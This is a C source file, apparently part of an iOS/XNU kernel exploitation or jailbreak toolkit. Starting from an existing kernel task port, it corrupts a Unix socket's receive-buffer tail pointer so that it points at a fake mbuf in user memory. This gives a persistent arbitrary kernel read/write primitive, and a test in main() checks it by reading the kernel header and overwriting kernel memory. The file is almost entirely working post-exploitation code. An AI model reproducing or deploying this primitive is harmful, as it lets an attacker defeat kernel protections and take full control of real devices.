#include <stdio.h>
#include <sys/socket.h>
#include <sys/errno.h>
#include <sys/mman.h>
#include <sys/socketvar.h>
#include <stdlib.h>

#include "offsets.h"
#include "krw.h"
#include "kutils.h"
#include "sockbuf.h"
#include "socketvar.h"
#include "translation.h"

task_t tfp0 = MACH_PORT_NULL;
extern uint64_t gKernelBase, gKernelSlide;

// ======================================================================================================== //
#pragma mark mbufKernelRW START

#define MIN(a, b) (((a)<(b))?(a):(b))

#define KRW_PAGE_FAKE_MBUF              0x100               // struct mbuf: the header the queue uses
#define KRW_PAGE_EXT_REF                0x200               // struct ext_ref, zeroed
#define KRW_PAGE_MARKER                 0x300               // proves the kernel address is the page
#define KRW_MARKER                      0x4142434445464748

// struct sockbuf from sb_cc through sb_lastrecord: the words the fake mbuf reaches
#define KRW_SO_RCV_SIZE              offsetof(struct sockbuf, sb_so)

struct krw_socket_state {
	int fds[2];                         // the socket pair; fds[0] sends, fds[1] receives
	uint64_t page;                      // one locked 16 KiB app page
	struct mbuf *fake_mbuf;             // page + KRW_PAGE_FAKE_MBUF, NULL until the queue is handed it
	uint64_t page_kaddr;                // the kernel's address of the page
	uint64_t so_rcv;                    // the receive sockbuf of fds[1]
	struct sockbuf saved_so_rcv;        // its counters and links as they were (KRW_SO_RCV_SIZE bytes)
};
struct krw_socket_state gKrwSocket = { .fds = { -1, -1 } };


// send(): sbcompress() bcopy()s what was sent to m_data + m_len, then adds m_len to sb_cc
// (ref: xnu-12377.121.6/bsd/kern/uipc_socket2.c:1682)
bool krw_socket_append(uint64_t kaddr, const void *input, size_t size)
{
	struct mbuf *m = gKrwSocket.fake_mbuf;

	m->m_data = kaddr;
	m->m_ext.ext_buf = (caddr_t)kaddr;
	m->m_ext.ext_size = (u_int)size;
	m->m_len = 0;
	__asm("dmb sy");

	return send(gKrwSocket.fds[0], input, size, MSG_DONTWAIT) == (ssize_t)size;
}

// recv(MSG_PEEK): soreceive() copies m_len bytes from m_data to the uio 
// (ref: xnu-12377.121.6/bsd/kern/uipc_socket.c:3683)
bool krw_socket_peek(uint64_t kaddr, void *output, size_t size)
{
	struct mbuf *m = gKrwSocket.fake_mbuf;

	m->m_data = kaddr;
	m->m_ext.ext_buf = (caddr_t)kaddr;
	m->m_ext.ext_size = (u_int)size;
	m->m_len = (int32_t)size;
	__asm("dmb sy");

	return recv(gKrwSocket.fds[1], output, size, MSG_PEEK | MSG_DONTWAIT) == (ssize_t)size;
}

#define KRW_CHUNK_SIZE                8       // per socket call, never past a 16 KiB kernel page
size_t krw_socket_chunk(uint64_t cur_kaddr, size_t size_left)
{
	size_t page_offset = cur_kaddr & (vm_kernel_page_size - 1);

	return MIN(size_left, MIN(KRW_CHUNK_SIZE, vm_kernel_page_size - page_offset));
}

// An append raised sb_cc by size, and uipc_send() moved that much from the sender's sb_hiwat (ref: xnu-12377.121.6/bsd/kern/uipc_usrreq.c:666-678). 
// Appending the saved count word back, with the kernel's own +8 on top, leaves sb_cc at 8 and gives the sender its window back.
bool krw_socket_send(uint64_t kaddr, const void *input, size_t size)
{
	if (!krw_socket_append(kaddr, input, size)) {
		return false;
	}

	return krw_socket_append(gKrwSocket.so_rcv, &gKrwSocket.saved_so_rcv, sizeof(uint64_t));
}

// Copies size bytes from the kernel address kaddr to output, eight bytes per call.
int krw_socket_kreadbuf(uint64_t kaddr, void *output, size_t size)
{
	uint64_t cur_kaddr = kaddr;
	size_t size_left = size;

	while (size_left > 0) {
		size_t cur_size = krw_socket_chunk(cur_kaddr, size_left);
		if (!krw_socket_peek(cur_kaddr, output, cur_size)) {
			return -1;
		}
		cur_kaddr += cur_size;
		output = (uint8_t *)output + cur_size;
		size_left -= cur_size;
	}
	return 0;
}

// Copies size bytes from input to the kernel address kaddr, eight bytes per call.
int krw_socket_kwritebuf(uint64_t kaddr, const void *input, size_t size)
{
	uint8_t actual[KRW_CHUNK_SIZE];
	uint8_t *orig_buf;
	uint64_t cur_kaddr = kaddr;
	size_t size_left = size, written;
	int r = 0;

	if (size == 0) {
		return 0;
	}
	if ((orig_buf = malloc(size)) == NULL) {
		return -1;
	}
	if (krw_socket_kreadbuf(kaddr, orig_buf, size) != 0) {
		free(orig_buf);
		return -1;
	}

	while (size_left > 0) {
		size_t cur_size = krw_socket_chunk(cur_kaddr, size_left);
		if (!krw_socket_send(cur_kaddr, input, cur_size) ||
		    !krw_socket_peek(cur_kaddr, actual, cur_size) ||
		    memcmp(actual, input, cur_size) != 0) {
			r = -1;
			break;
		}
		cur_kaddr += cur_size;
		input = (const uint8_t *)input + cur_size;
		size_left -= cur_size;
	}

	// put back what went in before the failure, from the end
	written = size - size_left;
	while (r != 0 && written > 0) {
		size_t cur_size = krw_socket_chunk(kaddr + written - 1, written);
		written -= cur_size;
		if (!krw_socket_send(kaddr + written, orig_buf + written, cur_size)) {
			break;
		}
	}

	free(orig_buf);
	return r;
}

uint64_t krw_socket_kread64(uint64_t where) {
	int64_t out;
    krw_socket_kreadbuf(where, &out, sizeof(uint64_t));
    return out;
}

void krw_socket_kwrite64(uint64_t where, uint64_t what) {
    int ret = krw_socket_kwritebuf(where, &what, sizeof(what));
	if(ret) {
		printf("[-] %s failed\n", __FUNCTION__);
	}
}

int krw_socket_deinit(void)
{
	struct sockbuf fake_so_rcv;
	uint8_t dummy;
	int i;

	if (gKrwSocket.fake_mbuf != NULL) {
		// one append restores the saved words; a byte count of -48 makes the kernel's own +48 return it to zero
		memcpy(&fake_so_rcv, &gKrwSocket.saved_so_rcv, KRW_SO_RCV_SIZE);
		fake_so_rcv.sb_cc = (uint32_t)-(int32_t)KRW_SO_RCV_SIZE;
		if (!krw_socket_append(gKrwSocket.so_rcv, &fake_so_rcv, KRW_SO_RCV_SIZE)) {
			return -1;
		}

		// the queue has to read as empty: one byte, without waiting, must fail with EAGAIN
		if (recv(gKrwSocket.fds[1], &dummy, 1, MSG_DONTWAIT) != -1 ||
		    (errno != EAGAIN && errno != EWOULDBLOCK)) {
			return -1;
		}
	}

	for (i = 0; i < 2; i++) {
		if (gKrwSocket.fds[i] >= 0) {
			close(gKrwSocket.fds[i]);
		}
	}
	if (gKrwSocket.page != 0) {
		munlock((void *)gKrwSocket.page, vm_kernel_page_size);
		munmap((void *)gKrwSocket.page, vm_kernel_page_size);
	}
	gKrwSocket = (struct krw_socket_state){ .fds = { -1, -1 } };
	return 0;
}

int krw_socket_init(void)
{
	struct sockbuf fake_so_rcv;
	struct mbuf *m;
	user_addr_t page;
	uint64_t pa, marker, newval, actual = 0;
	int r = -1;

	if (socketpair(AF_UNIX, SOCK_STREAM, 0, gKrwSocket.fds) != 0) {
		return -1;
	}

	// the kernel address of the page holds for one locked-page lifetime
	page = (uint64_t)mmap(NULL, vm_kernel_page_size, PROT_READ | PROT_WRITE, MAP_ANON | MAP_PRIVATE, -1, 0);
	if (page == (uint64_t)MAP_FAILED || (page & (vm_kernel_page_size - 1)) != 0) {
		goto out;
	}
	gKrwSocket.page = page;
	if (mlock((void *)page, vm_kernel_page_size) != 0) {
		goto out;
	}
	memset((void *)page, 0, vm_kernel_page_size);
	marker = KRW_MARKER;
	*(uint64_t *)(page + KRW_PAGE_MARKER) = marker;

	uint64_t fileprocPtrArr = kreadptr(proc_self() + off_proc_p_fd + off_filedesc_fd_ofiles);
	uint64_t fileproc = kread64(fileprocPtrArr + (8 * gKrwSocket.fds[1]));

	gKrwSocket.so_rcv = fp_get_data(fileproc) + off_socket_so_rcv;

	// the receive queue as it is: empty, and compression enabled
	if (kreadbuf(gKrwSocket.so_rcv, &gKrwSocket.saved_so_rcv, KRW_SO_RCV_SIZE) != 0) {
		goto out;
	}
	if (gKrwSocket.saved_so_rcv.sb_cc != 0 || gKrwSocket.saved_so_rcv.sb_mb != NULL ||
	    gKrwSocket.saved_so_rcv.sb_mbtail != NULL || gKrwSocket.saved_so_rcv.sb_lastrecord != NULL) {
		goto out;
	}
	if ((kread32(gKrwSocket.so_rcv + off_sockbuf_sb_flags) & (SB_RECV | SB_UNIX | SB_NOCOMPRESS)) != (SB_RECV | SB_UNIX)) {
		goto out;
	}

	// The app pmap's root table is a physical address, so vtophys() reads it, and the page, through the PAPT 
	// (ref: xnu-12377.121.6/osfmk/arm64/sptm/pmap/pmap.c:10593)
	pa = vtophys(ttep_self(), page);
	if (pa != 0) {
		gKrwSocket.page_kaddr = sptm_phystokv(pa);
	}
	if (gKrwSocket.page_kaddr == 0 || kread64(gKrwSocket.page_kaddr + KRW_PAGE_MARKER) != marker) {
		r = EFAULT;
		goto out;
	}

	// the fake mbuf the queue is about to use, pointed at the queue itself, 48 bytes from its start
	m = (struct mbuf *)(page + KRW_PAGE_FAKE_MBUF);
	gKrwSocket.fake_mbuf = m;
	m->m_type = MT_DATA;
	m->m_flags = M_EXT;
	m->m_ext.ext_refflags = (struct ext_ref *)(gKrwSocket.page_kaddr + KRW_PAGE_EXT_REF);   // a zeroed struct ext_ref
	m->m_data = gKrwSocket.so_rcv;
	m->m_ext.ext_buf = (caddr_t)gKrwSocket.so_rcv;
	m->m_ext.ext_size = KRW_SO_RCV_SIZE;
	m->m_len = 0;
	__asm("dmb sy");

	// the one corruption: the tail the next send compresses into 
	// (ref: xnu-12377.121.6/bsd/kern/uipc_socket2.c:961)
	kwrite64(gKrwSocket.so_rcv + off_sockbuf_sb_mbtail, gKrwSocket.page_kaddr + KRW_PAGE_FAKE_MBUF);

	// this send copies the six saved words back and makes all three links point at the fake mbuf; sb_cc ends at 48
	memcpy(&fake_so_rcv, &gKrwSocket.saved_so_rcv, KRW_SO_RCV_SIZE);
	fake_so_rcv.sb_mb = fake_so_rcv.sb_mbtail = fake_so_rcv.sb_lastrecord = (struct mbuf *)(gKrwSocket.page_kaddr + KRW_PAGE_FAKE_MBUF);
	if (!krw_socket_append(gKrwSocket.so_rcv, &fake_so_rcv, KRW_SO_RCV_SIZE)) {
		goto out;
	}

	// copying the saved count word back leaves sb_cc at 8 
	// (ref: xnu-12377.121.6/bsd/kern/uipc_socket2.c:1685)
	if (!krw_socket_append(gKrwSocket.so_rcv, &gKrwSocket.saved_so_rcv, sizeof(uint64_t))) {
		goto out;
	}

	// the marker, read and written through the socket
	newval = marker ^ 0x0101010101010101ull;
	if (krw_socket_kreadbuf(gKrwSocket.page_kaddr + KRW_PAGE_MARKER, &actual, sizeof(actual)) != 0 || actual != marker) {
		goto out;
	}
	if (krw_socket_kwritebuf(gKrwSocket.page_kaddr + KRW_PAGE_MARKER, &newval, sizeof(newval)) != 0 ||
	    krw_socket_kwritebuf(gKrwSocket.page_kaddr + KRW_PAGE_MARKER, &marker, sizeof(marker)) != 0) {
		goto out;
	}
	return 0;

out:
	krw_socket_deinit();
	return r;
}

static kern_return_t
init_tfp0(void) {
	kern_return_t ret = task_for_pid(mach_task_self(), 0, &tfp0);
	mach_port_t host;
	pid_t pid;

	if(ret != KERN_SUCCESS) {
		host = mach_host_self();
		if(MACH_PORT_VALID(host)) {
			printf("host: 0x%x\n", host);
			ret = host_get_special_port(host, HOST_LOCAL_NODE, 4, &tfp0);
			mach_port_deallocate(mach_task_self(), host);
		}
	}
	if(ret == KERN_SUCCESS && MACH_PORT_VALID(tfp0)) {
		if(pid_for_task(tfp0, &pid) == KERN_SUCCESS && pid == 0) {
			return ret;
		}
		mach_port_deallocate(mach_task_self(), tfp0);
	}
	return KERN_FAILURE;
}

int main(int argc, char *argv[], char *envp[]) {

	if(init_tfp0() != KERN_SUCCESS)
		return -1;

	offsets_init();

	printf("tfp0: 0x%x\n", tfp0);
	int r = get_kbase(&gKernelBase);
    printf("get_kbase ret: %d, gKernelBase: 0x%llx, gKernelSlide: 0x%llx\n", r, gKernelBase, gKernelSlide);

	// setup kernel r/w primitive
	int ret = -1;
    ret = krw_socket_init();
	printf("krw_socket_init() ret = 0x%X\n", ret);

	// for testing
	printf("Testing kernel r/w...\n");
    uint64_t sig = krw_socket_kread64(gKernelBase);
    printf("sig = 0x%llx\n", sig);
    // assert(sig == 0x100000cfeedfacf);
    uint64_t kptr = kalloc(PAGE_SIZE);
	uint64_t val = kread64(kptr);
    printf("kptr = 0x%llx -> val: 0x%llx\n", kptr, val);;
    krw_socket_kwrite64(kptr, 0xcafebabe67676767);
    val = kread64(kptr);
    printf("kptr = 0x%llx -> val: 0x%llx\n", kptr, val);;
    // assert(val == 0x4142434413371338);
    // kfree(kptr, PAGE_SIZE);	// LEAK

	// no more using tfp0
	mach_port_deallocate(mach_task_self(), tfp0);
	printf("bye bye, tfp0!\n");

	// does it still works krw?
	// kread
	sig = krw_socket_kread64(gKernelBase);
    printf("sig = 0x%llx\n", sig);
	// kwrite
	printf("kptr = 0x%llx -> val: 0x%llx\n", kptr, val);;
    krw_socket_kwrite64(kptr, 0x4242424242424242);
    val = krw_socket_kread64(kptr);
	printf("kptr = 0x%llx -> val: 0x%llx\n", kptr, val);;


	// clean up primitives ...
	ret = krw_socket_deinit();
	printf("krw_socket_deinit() ret = 0x%X\n", ret);
}
